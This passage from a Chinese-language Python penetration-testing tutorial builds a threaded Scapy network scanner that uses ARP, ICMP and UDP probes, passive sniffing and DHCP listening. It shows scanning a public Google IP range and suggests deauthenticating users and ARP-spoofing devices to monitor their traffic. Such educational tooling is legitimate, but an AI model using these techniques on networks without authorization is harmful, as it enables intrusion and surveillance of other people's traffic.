- **UDP 和 ICMP 扫描**：除了我们使用的 ARP 扫描外，高级网络扫描器还具有 UDP 和 ICMP 扫描，以增加更强的健壮性，因为某些设备可能不会响应 ARP 数据包。
- **DHCP 监听**：当设备通过 DHCP 数据包连接到网络时，添加其主机名。

值得注意的是，您将能够在任何平台上运行高级网络扫描器，包括 Windows。我已在 Windows 10 和 Kali Linux 上进行了测试，在两种环境中都能完美运行。

我们将广泛使用`threading`模块；嗅探器应在单独的线程中运行，UDP 和 ICMP 扫描器以及 DHCP 监听器也应如此。

除此之外，您还将有机会学习 Python 内置标准库中提供的一个便捷模块，即`ipaddress`。

`ipaddress`模块提供了轻松操作和生成 IP 地址的功能；我将在讲解过程中逐步解释一切。

除了 Scapy 库外，我们还需要安装`pandas`以便轻松打印和处理网络设备数据：

```bash
pip install pandas
```

此程序的代码最长，超过 500 行代码，使用了六个模块。首先，打开一个名为`advanced_network_scanner.py`的新 Python 文件，并导入必要的库：

```python
from scapy.all import *
import ipaddress
import threading
import time
import pandas as pd
import logging

log = logging.getLogger("scapy.runtime")
log.setLevel(logging.ERROR)  # 移除 scapy 警告
```

由于我们将使用线程，因此需要一个锁来确保一次只打印一个：

```python
# 打印锁以避免重叠打印
print_lock = threading.Lock()

# 每个块的 IP 地址数量
NUM_IPS_PER_CHUNK = 10
```

每当线程想要向控制台打印时，就会获取`print_lock`，从而避免线程同时打印导致的重叠。

在 Python 中，当使用`with`语句获取锁时，其他线程的所有获取锁的尝试都会被阻塞，直到锁被释放（退出`with`语句）。

`NUM_IPS_PER_CHUNK`常量是 ICMP 和 UDP 扫描器使用的每个线程扫描的 IP 地址数量，数量越少，生成的线程越多，因此扫描速度越快。

## 实现扫描函数

接下来，让我们定义用于扫描网络的三个主要函数，首先是我们的 ARP 扫描器，它与本章前面部分在简单网络扫描器中所做的类似：

```python
# 一个用于 ARP 扫描网络或单个 IP 的函数
def get_connected_devices_arp(ip, timeout=3):
    # 创建一个列表来存储已连接的设备
    connected_devices = []
    # 创建一个 ARP 请求
    arp_request = Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip)
    # 发送数据包并接收响应
    answered_list = srp(arp_request, timeout=timeout, verbose=False)[0]
    # 解析响应
    for element in answered_list:
        # 创建一个字典来存储 IP 和 MAC 地址
        # 并将其添加到列表中
        connected_devices.append({"ip": element[1].psrc, "mac": element[1].hwsrc, "hostname": None, "vendor_id": None})
    # 返回已连接设备的列表
    return connected_devices
```

正如我们之前所做的，我们向所有设备发送 ARP 请求并等待 ARP 回复。

接下来，让我们创建一个用于发送 ICMP 回显的函数：

```python
# 一个通过 ICMP 扫描网络的函数
def get_connected_devices_icmp(ip, timeout=3):
    # with print_lock:
    #   print(f"[*] Scanning {ip} using ICMP")
    # 创建一个列表来存储已连接的设备
    connected_devices = []
    # 创建一个 ICMP 数据包
    icmp_packet = IP(dst=ip)/ICMP()
    # 发送数据包并接收响应
    response = sr1(icmp_packet, timeout=timeout, verbose=False)
    # 检查响应是否不为空
    if response is not None:
        # 创建一个字典来存储 IP 和 MAC 地址
        # with print_lock:
        #   print(f"[*] ICMP response from {response.src}")
        # 将设备添加到列表中
        connected_devices.append({"ip": response.src, "mac": None, "hostname": None, "vendor_id": None})
    # 返回已连接设备的列表
    return connected_devices
```

此函数获取参数中的 IP 地址，并返回已连接设备的列表。当然，如果`ip`是活动的，将只返回一个 IP 地址，否则返回空列表。

上述代码执行的操作与`ping`命令完全相同，但使用 Scapy 以编程方式实现。

接下来，下面是负责通过 UDP 扫描 IP 地址的函数：

```python
# 一个通过 UDP 扫描网络的函数
def get_connected_devices_udp(ip, timeout=3):
    # with print_lock:
    #   print(f"[*] Scanning {ip} using UDP")
    # 创建一个列表来存储已连接的设备
    connected_devices = []
    # 创建一个 UDP 数据包
    udp_packet = IP(dst=ip)/UDP(dport=0)
    # 发送数据包并接收响应
    response = sr1(udp_packet, timeout=timeout, verbose=False)
    # 检查响应是否不为空
    if response is not None:
        # 创建一个字典来存储 IP 和 MAC 地址
        # with print_lock:
        #   print(f"[*] UDP response from {response.src}")
        # 将新设备添加到列表中
        connected_devices.append({"ip": response.src, "mac": None, "hostname": None, "vendor_id": None})
    # 返回已连接设备的列表
    return connected_devices
```

上述函数使用 UDP 协议对关闭的端口（端口 0 是最可能关闭的端口）进行 ping 操作，这会从活动主机产生 ICMP 端口不可达错误，如 Scapy 文档中所述。

## 编写实用函数

接下来，我们需要为网络扫描器定义许多实用函数；有些是无聊但必要的函数。让我们从一个发送 ARP 请求以获取网络中特定 IP 地址的 MAC 地址的函数开始：

```python
def get_mac(ip, timeout=3):
    """返回设备的 MAC 地址"""
    connected_device = get_connected_devices_arp(ip, timeout)
    # 检查已连接设备列表是否不为空
    if connected_device:
        try:
            # 返回 MAC 地址
            return connected_device[0]["mac"]
        except (IndexError, KeyError):
            # 如果未收到响应，则返回 None
            return None
```

我们使用之前定义的`get_connected_devices_arp()`函数来获取已连接的设备，并提取该设备的 MAC 地址。

接下来，让我们创建一个将子网（使用 CIDR 表示法）转换为该子网下 IP 地址列表的函数：

```python
# 一个从子网获取 IP 地址列表的函数
def get_ip_subnet(subnet):
    # 创建一个列表来存储 IP 地址
    ip_subnet = []
    # 遍历子网中的 IP 地址
    for ip_int in ipaddress.IPv4Network(subnet):
        # 将 IP 地址添加到列表中
        ip_subnet.append(str(ip_int))
    # 返回 IP 地址列表
    return ip_subnet
```

我们将在 ICMP 和 UDP 扫描器中使用此函数，以便将 IP 地址分配到我们将要生成的线程中。

这是我们第一次使用`ipaddress`模块。在这里，我们使用`IPv4Network()`类表示一个 32 位的 IPv4 网络。它接受子网作为地址。例如，`192.168.1.0/24`是此类接受的子网。

`IPv4Network()`的妙处在于我们可以遍历它并提取该子网下的所有 IP 地址。对于我们的示例，`192.168.1.0/24`将返回从`192.168.1.0`到`192.168.1.255`的所有 IP 地址；我们将它们存储在`ip_subnet`列表中，然后返回它们。

我们的下一个实用函数是一个提取网络设置信息的函数：网关 IP、子网和网络掩码：

```python
# 一个获取网关、子网和网络掩码的函数
def get_gateway_subnet_netmask(iface):
    """返回网关、子网和网络掩码"""
    # 根据操作系统获取接口名称
    iface_name = iface.network_name if os.name == "nt" else iface
    # 获取接口的路由
    routes = [route for route in conf.route.routes if route[3] == iface_name]
    subnet, gateway, netmask = None, None, None
    # 遍历路由
    for route in routes:
        if route[2] != "0.0.0.0":
            gateway = route[2]
        elif str(ipaddress.IPv4Address(route[0])).endswith(".0"):
            subnet = str(ipaddress.IPv4Address(route[0]))
            netmask = str(ipaddress.IPv4Address(route[1]))
            break
    return gateway, subnet, netmask
```

此函数为给定的接口名称提取上述信息，因此如果您的网卡连接到特定网络，它将使用 Scapy 获取网关 IP、子网和网络掩码。当用户未指定子网时，我们将使用此作为默认扫描子网。

Scapy 中的网络掩码采用点分十进制格式（例如`255.255.255.0`），我们需要一种方法将其转换为 CIDR 表示法（例如`/24`），以便我们可以使用上面的`get_ip_subnet()`来获取 IP 地址。因此，下面的函数将点分十进制网络掩码转换为二进制，并计算其中 1 的数量，从而得到 CIDR 格式的网络掩码：

```python
# 一个将网络掩码从点分十进制转换为 CIDR 的函数
def netmask_to_cidr(netmask):
    """将网络掩码从点分十进制转换为 CIDR"""
    binary_str = ""
    for octet in netmask.split("."):
        # 将八位字节转换为二进制
        binary_str += bin(int(octet))[2:].zfill(8)
    # 返回二进制字符串中 1 的数量
    return str(len(binary_str.rstrip("0")))
```

接下来，我定义三个用于验证 IP 地址的函数，第一个用于验证子网：

```python
def is_valid_subnet_cidr(subnet_cidr):
    """确定字符串是否为有效的<subnet>/<cidr>地址"""
    try:
        # 分割子网和 CIDR
        subnet, cidr = subnet_cidr.split("/")
        # 检查 CIDR 是否有效
        if not 0 <= int(cidr) <= 32:
            return False
        # 检查子网是否有效
        ipaddress.IPv4Network(subnet_cidr)  # 如果无效则抛出 ValueError
        # 如果子网和 CIDR 都有效，则返回 True
        return True
    except ValueError:
        # 如果子网和 CIDR 无效，则返回 False
        return False
```

当子网采用 CIDR 表示法时，上述函数返回`True`，否则返回`False`。

其次，一个验证 IP 地址范围的函数：

```python
# 一个验证 IP 地址范围的函数
def is_valid_ip_range(ip_range):
    """确定字符串是否为有效的<start>-<end> IP 地址范围"""
    try:
        # 分割起始和结束 IP 地址
        start, end = ip_range.split("-")
        # 检查起始和结束 IP 地址是否有效
        if not is_valid_ip(start) or not is_valid_ip(end):
            return False
        # 如果起始和结束 IP 地址都有效，则返回 True
        return True
    except ValueError:
        # 如果起始和结束 IP 地址无效，则返回 False
        return False
```

由于我们允许用户（不太了解 CIDR 表示法）指定要扫描的 IP 地址范围，因此我们使用上述函数来确定 IP 范围是否有效。

第三，`is_valid_ip_range()`使用`is_valid_ip()`函数来验证单个 IP 地址，以下是其实现：

```python
def is_valid_ip(ip):
    """确定字符串是否为有效的 IP 地址"""
    try:
        # 检查 IP 地址是否有效
        ipaddress.ip_address(ip)
        # 如果 IP 地址有效，则返回 True
        return True
    except ValueError:
        # 如果 IP 地址无效，则返回 False
        return False
```

每当 IP 地址无效时，`ip_address()`函数会引发`ValueError`，因此这是我们判断文本是否为 IP 地址的指标。

最后，到目前为止我们见过的所有实用函数中最有用的一个；将 IP 范围转换为子网：

```python
def ip_range_to_subnets(ip_range):
    """一个将 IP 地址范围转换为子网列表的函数，假设该范围有效"""
    # 分割起始和结束 IP 地址
    start_ip, end_ip = ip_range.split("-")
    # 返回子网列表
    return [str(ip) for ip in ipaddress.summarize_address_range(ipaddress.IPv4Address(start_ip), ipaddress.IPv4Address(end_ip))]
```

上述函数接受一个 IP 地址范围（例如`192.168.1.1-192.168.1.255`）并将其转换为子网列表，以供扫描器稍后使用；它使用了便捷的`summarize_address_range()`函数来实现此功能。

## 创建扫描器类

现在我们已经编写了所有实用函数，让我们开始编写扫描器。首先是`ARPScanner`类：

```python
class ARPScanner(threading.Thread):
    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__()
        self.subnets = subnets
        self.timeout = timeout
        self.interval = interval
        # 为线程设置名称
        self.name = f"ARPScanner-{subnets}-{timeout}-{interval}"
        self.connected_devices = []
        self.lock = threading.Lock()

    def run(self):
        try:
            while True:
                for subnet in self.subnets:
                    connected_devices = get_connected_devices_arp(subnet, self.timeout)
                    with self.lock:
                        self.connected_devices += connected_devices
                    # with print_lock:
                    #   print(f"[+] Got {len(self.connected_devices)} devices from {self.subnets} using ARP")
                time.sleep(self.interval)
        except KeyboardInterrupt:
            print(f"[-] Stopping {self.name}")
            return
```

此类（像即将出现的其他类一样）扩展了`threading`模块中的`Thread`类，表明这不会在主线程中运行，而是在单独的线程中运行。

该类接收`subnets`列表、以秒为单位的超时时间以及间隔（也以秒为单位），指示下一次扫描何时执行。

当我们从外部调用`.start()`时，`run()`函数会在底层被调用。在`ARPScanner`的`run()`方法中，我们遍历子网列表，扫描每个子网中的已连接设备（使用我们在开头定义的`get_connected_devices_arp()`函数），并将它们附加到我们的`connected_devices`列表中。

我们在`while`循环中持续运行此操作，并在完成后休眠`self.interval`秒。

当然，您可能想知道这段代码是否会永远运行下去，是的，您是对的。然而，生成 ARP 扫描器的线程将是一个守护线程，这意味着它在主线程结束时结束（例如，当我们按 CTRL+C 时）。

接下来，ICMP 和 UDP 扫描器的大部分代码是相同的。因此，我编写了一个父类，其中包含两者的共同点：

```python
# 抽象扫描器类
class Scanner(threading.Thread):
    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__()
        self.subnets = subnets
        self.timeout = timeout
        self.interval = interval
        self.connected_devices = []
        self.lock = threading.Lock()

    def get_connected_devices(self, ip_address):
        # 此方法应在子类中实现
        raise NotImplementedError("此方法应在 UDPScanner 或 ICMPScanner 中实现")

    def run(self):
        while True:
            for subnet in self.subnets:
                # 从子网获取 IP 地址
                ip_addresses = get_ip_subnet(subnet)
                # 将 IP 地址分成块以进行线程处理
                ip_addresses_chunks = [ip_addresses[i : i + NUM_IPS_PER_CHUNK] for i in range(0, len(ip_addresses), NUM_IPS_PER_CHUNK)]
                # 创建一个列表来存储线程
                threads = []
                # 遍历 IP 地址块
                for ip_addresses_chunk in ip_addresses_chunks:
                    # 创建一个线程
                    thread = threading.Thread(target=self.scan, args=(ip_addresses_chunk,))
                    # 将线程添加到列表中
                    threads.append(thread)
                    # 启动线程
                    thread.start()
                # 遍历线程
                for thread in threads:
                    # 连接线程，也许应该删除此循环，因为其他子网正在等待
                    # （如果有多个子网）
                    thread.join()
            time.sleep(self.interval)

    def scan(self, ip_addresses):
        for ip_address in ip_addresses:
            connected_devices = self.get_connected_devices(ip_address)
            with self.lock:
                self.connected_devices += connected_devices
```

UDP 和 ICMP 扫描器之间的主要区别在于`get_connected_devices()`方法。因此，在父类中，我引发`NotImplementedError`以表明此类不应被实例化。

`run()`方法与 ARP 扫描器非常相似。但是，我们使用`get_ip_subnet()`实用函数来获取要扫描的 IP 地址列表；然后我们将这些 IP 地址分成块，以生成多个线程来扫描它们。我们还会休眠`self.interval`秒，然后再次执行相同的操作。

`scan()`方法遍历 IP 地址，并通过调用`self.get_connected_devices()`方法（稍后由 ICMP 和 UDP 扫描器类实现）扫描每个 IP。之后，它将已连接的设备添加到`self.connected_devices`属性中。

接下来，让我们编写`ICMPScanner()`和`UDPScanner()`类：

```python
class ICMPScanner(Scanner):
    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__(subnets, timeout, interval)
        # 为线程设置名称
        self.name = f"ICMPScanner-{subnets}-{timeout}-{interval}"

    def get_connected_devices(self, ip_address):
        return get_connected_devices_icmp(ip_address, self.timeout)

class UDPScanner(Scanner):
    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__(subnets, timeout, interval)
        # 为线程设置名称
        self.name = f"UDPScanner-{subnets}-{timeout}-{interval}"

    def get_connected_devices(self, ip_address):
        return get_connected_devices_udp(ip_address, self.timeout)
```

我们只是为线程添加了一个名称，并重写了`get_connected_devices()`方法。每个类都使用其扫描函数。

除了 ARP、UDP 和 ICMP 扫描器外，被动监控是发现已连接设备的另一种有用方式。换句话说，持续嗅探网络中的数据包，并搜索正在网络中通信的设备。

因此，另一个用于被动监控的类：

```python
class PassiveSniffer(threading.Thread):
    def __init__(self, subnets):
        super().__init__()
        self.subnets = subnets
        self.connected_devices = []
        self.lock = threading.Lock()
        self.networks = [ipaddress.IPv4Network(subnet) for subnet in self.subnets]
        # 添加停止事件
        self.stop_sniff = threading.Event()

    def run(self):
        sniff(
            prn=self.process_packet,  # 处理数据包的函数
            store=0,  # 不将数据包存储在内存中
            stop_filter=self.stop_sniffer,  # 当 stop_sniff 被设置时停止嗅探
        )

    def process_packet(self, packet):
        # 检查数据包是否有 IP 层
        if packet.haslayer(IP):
            # 获取源 IP 地址
            src_ip = packet[IP].src
            # 检查源 IP 地址是否在子网中
            if self.is_ip_in_network(src_ip):
                # 获取 MAC 地址
                src_mac = packet[Ether].src
                # 创建一个字典来存储设备信息
                device = {"ip": src_ip, "mac": src_mac, "hostname": None, "vendor_id": None}
                # 将设备添加到列表中
                if device not in self.connected_devices:
                    with self.lock:
                        self.connected_devices.append(device)
                # with print_lock:
                #   print(f"[+] Found {src_ip} using passive sniffing")
            # 寻找 DHCP 数据包
            if packet.haslayer(DHCP):
                # 首先将这些变量初始化为 None
                target_mac, requested_ip, hostname, vendor_id = [None] * 4
                # 获取请求者的 MAC 地址
                if packet.haslayer(Ether):
                    target_mac = packet.getlayer(Ether).src
                # 获取 DHCP 选项
                dhcp_options = packet[DHCP].options
                for item in dhcp_options:
                    try:
                        label, value = item
                    except ValueError:
                        continue
                    if label == "requested_addr":
                        requested_ip = value
                    elif label == "hostname":
                        # 获取设备的主机名
                        hostname = value.decode()
                    elif label == "vendor_class_id":
                        # 获取供应商 ID
                        vendor_id = value.decode()
                # 创建一个字典来存储设备信息
                device = {"ip": requested_ip, "mac": target_mac, "hostname": hostname, "vendor_id": vendor_id}
                with print_lock:
                    print(f"[+] Found {requested_ip} using DHCP: {device}")
                # 将设备添加到列表中
                if device not in self.connected_devices:
                    with self.lock:
                        self.connected_devices.append(device)

    def is_ip_in_network(self, ip):
        # 检查 IP 地址是否在子网中
        for network in self.networks:
            if ipaddress.IPv4Address(ip) in network:
                return True
        return False

    def join(self):
        # 设置停止嗅探事件
        self.stop_sniff.set()
        # 连接线程
        super().join()

    def stop_sniffer(self, packet):
        return self.stop_sniff.is_set()
```

这个类很独特；它不向网络发送任何数据包，只监听它们。

`process_packet()`方法查找 IP 数据包，并查看该数据包的源 IP 是否在我们要扫描的网络中（使用`self.is_ip_in_network()`方法）。如果是这种情况，我们将其添加到`self.connected_devices`中。

这里还有 DHCP 监听功能。在`process_packet()`方法的第二个`if`语句中，我们正在寻找包含有关尝试连接到网络的设备信息的 DHCP 数据包。如果成功捕获，我们将信息添加到我们的`self.connected_devices`列表属性中。

此类不会是守护线程。因此，必须调用`join()`方法来停止嗅探器。我们借助`threading.Event()`来实现这一点；我们将其传递给`sniff()`函数中的`stop_filter`属性。如果事件被设置（通过调用`.set()`方法），`is_set()`函数将返回`False`，从而停止嗅探；这是一种在不强制中断的情况下停止嗅探的好方法。

对于我们的最后一个类，我们需要一个将我们定义的所有扫描器组合成一个类的类，这样我们只需调用一次，它就会根据传递的参数为我们执行扫描：

```python
# 扫描器之间的聚合类
class NetworkScanner(threading.Thread):
    def __init__(self, subnets, timeout=3, **kwargs):
        super().__init__()
        self.subnets = subnets
        self.timeout = timeout
        self.daemon = True
        self.connected_devices = pd.DataFrame(columns=["ip", "mac"])
        self.arpscanner_interval = kwargs.get("arpscanner_interval", 60)
        self.udpscanner_interval = kwargs.get("udpscanner_interval", 60)
        self.icmpscanner_interval = kwargs.get("icmpscanner_interval", 60)
        self.interval = kwargs.get("interval", 5)
        self.lock = threading.Lock()
        # 创建一个列表来存储线程
        self.threads = []

    def run(self):
        # 创建一个 DataFrame 来存储已连接的设备
        connected_devices = pd.DataFrame(columns=["ip", "mac"])
        # 为 ARP 扫描器创建一个线程
        if self.arpscanner_interval:
            thread = ARPScanner(self.subnets, self.timeout, self.arpscanner_interval)
            self.threads.append(thread)
            thread.start()
        # 为 UDP 扫描器创建一个线程
        if self.udpscanner_interval:
            thread = UDPScanner(self.subnets, self.timeout, self.udpscanner_interval)
            self.threads.append(thread)
            thread.start()
        # 为 ICMP 扫描器创建一个线程
        if self.icmpscanner_interval:
            thread = ICMPScanner(self.subnets, self.timeout, self.icmpscanner_interval)
            self.threads.append(thread)
            thread.start()
        while True:
            # 遍历线程
            for thread in self.threads:
                # 将已连接的设备添加到 DataFrame 中
                with thread.lock:
                    connected_devices = pd.concat([connected_devices, pd.DataFrame(thread.connected_devices)])
            # 当 MAC 为 None 时获取 MAC 地址
            try:
                connected_devices["mac"] = connected_devices.apply(lambda x: get_mac(x["ip"]) if x["mac"] is None else x["mac"], axis=1)
            except ValueError:
                pass  # 很可能 DataFrame 为空
            # 设置已连接的设备
            with self.lock:
                self.connected_devices = pd.concat([self.connected_devices, connected_devices])
            time.sleep(self.interval)
```

此类接受扫描器的间隔秒数。如果间隔为 0，则该扫描器根本不会运行。

在`run()`方法中，我们调用扫描器并将已连接的设备连接在一起；我们甚至使用`get_mac()`函数来获取 MAC 地址（如果某个 IP 地址没有 MAC 地址，这在 ICMP 和 UDP 扫描器中是这种情况）。

当然，您会说许多 IP 地址会重复，因为所有扫描器都是单独运行的，并且到目前为止没有通信方式。

这个高级网络扫描器的强大之处在于，如果一个扫描器没有检测到设备，另一个扫描器会检测到。因此，为了能够合并 IP 地址，下面的函数负责此操作：

```python
# 一个将 NetworkScanner 类和 PassiveSniffer 中的已连接设备聚合的函数
def aggregate_connected_devices(previous_connected_devices, network_scanner, passive_sniffer):
    # 从网络扫描器获取已连接的设备
    with network_scanner.lock:
        connected_devices = network_scanner.connected_devices
    # 从被动嗅探器获取已连接的设备
    if passive_sniffer:
        with passive_sniffer.lock:
            passive_devices = passive_sniffer.connected_devices
    else:
        # 创建一个空列表
        passive_devices = []
    # 组合来自先前扫描、网络扫描器和被动嗅探器的已连接设备
    connected_devices = pd.concat([
        previous_connected_devices,
        connected_devices,
        pd.DataFrame(passive_devices, columns=["ip", "mac", "hostname", "vendor_id"])  # 将列表转换为 DataFrame
    ])
    # 删除信息最少的重复 IP 地址
    connected_devices = connected_devices.sort_values(["mac", "hostname", "vendor_id"], ascending=False).drop_duplicates("ip", keep="first")
    # connected_devices.drop_duplicates(subset="ip", inplace=True)
    # 删除 IP 地址为 None 的行
    connected_devices.dropna(subset=["ip"], inplace=True)
    # 按 IP 地址对已连接的设备进行排序并重置索引
    connected_devices = connected_devices.sort_values(by="ip")
    connected_devices = connected_devices.reset_index(drop=True)
    return connected_devices
```

聚合函数接受先前已连接的设备、`NetworkScanner()`和`PassiveSniffer()`实例，并将所有已连接的设备组合成一个准备就绪的 DataFrame。

连接后，我们删除信息最少的重复 IP 地址（某些 IP 地址使用我们的 DHCP 监听器带有 MAC、主机名和供应商 ID，因此我们需要保留此信息），并在返回之前对它们进行排序。

## 编写主代码

最后，`main()`函数：

```python
def main(args):
    if not args.network:
        # 获取 gsn
        _, subnet, netmask = get_gateway_subnet_netmask(conf.iface)
        # 获取 CIDR
        cidr = netmask_to_cidr(netmask)
        subnets = [f"{subnet}/{cidr}"]
    else:
        # 检查传递的网络是否为有效的<subnet>/<cidr>格式
        if is_valid_subnet_cidr(args.network):
            subnets = [args.network]
        elif is_valid_ip_range(args.network):
            # 将 IP 范围转换为子网
            subnets = ip_range_to_subnets(args.network)
            print(f"[+] Converted {args.network} to {subnets}")
        else:
            print(f"[-] Invalid network: {args.network}")
            # 获取 gsn
            _, subnet, netmask = get_gateway_subnet_netmask(conf.iface)
            # 获取 CIDR
            cidr = netmask_to_cidr(netmask)
            subnets = [f"{subnet}/{cidr}"]
            print(f"[*] Using the default network: {subnets}")
    # 如果指定了，则启动被动嗅探器
    if args.passive:
        passive_sniffer = PassiveSniffer(subnets)
        passive_sniffer.start()
    else:
        passive_sniffer = None
    connected_devices = pd.DataFrame(columns=["ip", "mac"])
    # 创建网络扫描器对象
    network_scanner = NetworkScanner(subnets, timeout=args.timeout,
                                     arpscanner_interval=args.arp, udpscanner_interval=args.udp,
                                     icmpscanner_interval=args.icmp, interval=args.interval)
    network_scanner.start()
    # 休眠 5 秒，给用户时间阅读一些日志消息
    time.sleep(5)
    try:
        while True:
            # 聚合已连接的设备
            connected_devices = aggregate_connected_devices(connected_devices, network_scanner, passive_sniffer)
            # 制作已连接设备的副本 DataFrame
            printing_devices_df = connected_devices.copy()
            # 在开头添加索引列，从 1 到 n
            printing_devices_df.insert(0, "index", range(1, len(printing_devices_df) + 1))
            # 重命名列
            printing_devices_df.columns = ["Device", "IP Address", "MAC Address", "Hostname", "DHCP Vendor ID"]
            # 清屏
            os.system("cls" if os.name == "nt" else "clear")
            # 打印 DataFrame
            if not printing_devices_df.empty:
                with print_lock:
                    print(printing_devices_df.to_string(index=False))
            # 休眠几秒钟
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("[+] Stopping the network scanner")
        # 如果被动嗅探器正在运行，则停止它
        if passive_sniffer:
            passive_sniffer.join()
```

首先，`main()`函数将检查是否将网络传递给脚本。如果是，我们检查传递的网络文本是否为有效的子网地址。如果有效，我们创建一个包含一个子网的列表。如果不是，我们检查它是否是 IP 范围，并将其转换为子网。

如果未指定网络或指定格式错误，我们将使用`get_gateway_subnet_netmask()`实用函数自动检测默认接口的网络。

其次，如果传递了`passive`参数，我们将启动被动嗅探器。

第三，我们启动网络扫描器并传递间隔。之后，我们启动主程序循环，该循环不断从扫描器中提取已连接的设备，使用`aggregate_connected_devices()`函数聚合它们，最后打印它们。

如果检测到 CTRL+C，我们通过`KeyboardInterrupt`检测到它，并在运行时停止被动嗅探器。

对于最终代码，让我们使用`argparse`模块解析命令行参数并将其传递给`main()`函数：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Advanced Network Scanner")
    parser.add_argument("-n", "--network", help="要扫描的网络，格式为<subnet>/<cidr>，例如 192.168.1.0/24。"
                                                "或者 IP 地址范围，例如 192.168.1.1-192.168.1.255"
                                                "如果未指定，将自动检测默认接口的网络")
    parser.add_argument("-t", "--timeout", help="每次扫描的超时时间，默认为 3 秒", type=float, default=3.0)
    parser.add_argument("-a", "--arp", help="ARP 扫描器间隔（秒），默认为 60 秒", type=int, default=60)
    parser.add_argument("-u", "--udp", help="UDP 扫描器间隔（秒），默认为 60 秒", type=int, default=60)
    parser.add_argument("-p", "--icmp", help="ICMP 扫描器间隔（秒），默认为 60 秒", type=int, default=60)
    parser.add_argument("-i", "--interval", help="打印已连接设备的间隔（秒），默认为 5 秒", type=int, default=5)
    parser.add_argument("--passive", help="使用被动嗅探", action="store_true")
    # 解析参数
    args = parser.parse_args()
    # 运行程序
    main(args)
```

好的，总共要传递七个参数：

- 要扫描的网络，采用子网或 IP 范围格式。如前所述，如果未指定，将自动检测网络。
- 每次扫描的超时时间（秒）；默认为 3。
- ARP 扫描器间隔，默认为 60 秒，意味着 ARP 扫描器每 60 秒运行一次。如果设置为 0，则禁用 ARP 扫描器。
- 与 ARP 扫描器相同的行为，但用于 UDP 扫描器。
- 与上面相同，但用于 ICMP 扫描器。
- 打印已连接设备的间隔（秒）；默认为 5。
- 是否运行被动监控（即`--passive`标志）。

## 运行程序

太棒了！我们终于完成了！现在让我们运行我们的程序。

所有扫描器都会自动运行，无需指定它们。在不传递任何内容的情况下启动脚本：

```bash
python advanced_network_scanner.py
```

程序将运行并持续扫描活动的 IP 地址，直到您通过 CTRL+C 退出。

默认情况下，ARP、ICMP 和 UDP 扫描器已启用，每 60 秒运行一次；您可以更改每个扫描器的间隔：

```bash
python advanced_network_scanner.py -a 30 -u 120 -p 120
```

下面的执行将每 30 秒运行一次 ARP 扫描器，每两分钟运行一次 UDP 和 ICMP 扫描器。

某些设备可能离扫描器太远，导致数据包返回延迟。因此，超时参数允许您调整此设置。您可以增加它以等待更长时间，或减少它以等待更短时间。默认情况下，超时参数为 3 秒；让我们将其更改为 1 以进行更快的扫描：

```bash
python advanced_network_scanner.py –t 1
```

您还可以使用该程序扫描您选择的专用网络。如果您的设备连接到多个网络（通过多个网卡），您可以：

```bash
python advanced_network_scanner.py -n 192.168.43.0/24
```

这将扫描`192.168.43.0/24`子网。您也可以将其用于 Internet 上的 IP 扫描（扫描 Google 的 IP 范围之一）：

```bash
python advanced_network_scanner.py -n 216.58.192.0-216.58.223.255 -a 300 -p 300 -u 300
```

由于 IP 范围有点大，我已将扫描器间隔增加到 5 分钟。运行它，几分钟后，您将获得该范围内的活动 IP 地址列表。

回到本地网络扫描。被动嗅探器是脚本的一个巨大优势；让我们添加它：

```bash
python advanced_network_scanner.py --passive
```

现在，使用 ARP、UDP、ICMP 扫描器和被动嗅探器检测设备要快得多。执行几分钟后，这是我的输出：

![](img/image-82ttq9gt.jpg)

这太棒了；您可以看到我们的网络扫描器现在更加健壮，所有设备都被检测到了（我在路由器仪表板中确认了这一点）；某些设备不回复 ICMP，UDP 会检测到它们，某些设备不发送 ARP 回复，ICMP 或 UDP 扫描器会检测到它们。

DHCP 监听器也按预期工作；程序检测到了三个设备的主机名，因为这三个设备在我们运行脚本后连接到了网络。

我们还知道，仅通过 DHCP 请求数据包，`192.168.1.105`和`192.168.1.109`设备是 Windows 机器，因为它们使用`MSFT 5.0`作为其 DHCP 类供应商标识符。我们还知道`192.168.1.100`（我的手机）是运行 Android 12 的 Android 手机。

## 最后的话与扩展程序的提示

好了！我们的程序到此结束。剩下的段落是一些提示，供您进一步扩展程序并添加更多功能。

我要求您做的第一个代码更改是添加将接口名称传递给程序的功能。目前，该程序仅使用默认网卡。但是，如果您有多个网络接口，则可能需要在每个操作中指定接口名称。

添加起来并不难，因为数据包发送函数（例如`srp()`和`sr1()`函数）和`sniff()`函数已经具有`iface`属性；您只需在我们创建的类中添加传递即可。

请注意，我们没有在扫描器或被动监控中打印任何消息；您可以取消注释打印以查看程序的工作方式。但是，为了在大型程序中进行更可靠的日志记录，请考虑使用`logging`模块（我们已经导入了它）将消息记录到日志文件中，而不是打印到控制台。

您还需要为日志记录到文件创建一个单独的锁，因为多个线程可以同时读取和写入，这可能导致数据丢失和文本重叠。

由于您知道 DHCP 请求数据包可以提供很多有用的信息，您可以使用我们在前面部分制作的取消认证脚本来取消认证网络用户，以便他们再次发出 DHCP 请求。因此，您将能够获取主机名和 DHCP 供应商 ID。

另一个功能是添加 MAC 供应商查找。我相信许多 API 可以免费将 MAC 地址转换为 MAC 供应商名称；这将为每个设备及其网卡的制造地点添加更多信息。

在 ICMP 扫描器中，我们依赖 ICMP 回复来查看设备是否已启动。如果您长时间运行程序，某些设备不再连接但仍保留在您的列表中。

因此，添加一个新列来显示 ICMP 回复的延迟（就像`ping`命令一样）将是一个好主意。如果延迟不再显示，这是一个很好的指标，表明设备不再连接，您可以将其从列表中省略。

另一个小功能是您可以使用`colorama`模块为设备类型着色。例如，您可以将网关（即接入点）与其他设备以及您的个人设备用不同的颜色着色（以便区分）。

一个大而令人兴奋的功能是，您可以对检测到的设备执行 ARP 欺骗，从而能够监控通过 Internet 的所有流量。

在这种情况下，您可以看到很多有用的东西，例如正在访问的网站、DNS 请求、上传或下载的数据量等等。

## 章节总结

在本章中，我们使用 Scapy 工具构建了用于网络渗透测试的便捷工具。我们首先制作了一个简单的网络扫描器和 DHCP 监听器。然后，我们利用网卡的监控模式执行各种攻击，例如将 Wi-Fi 用户从其网络中踢出、伪造接入点以及构建 Wi-Fi 扫描器。我们还执行了最常见的拒绝服务攻击之一，即 SYN 泛洪。

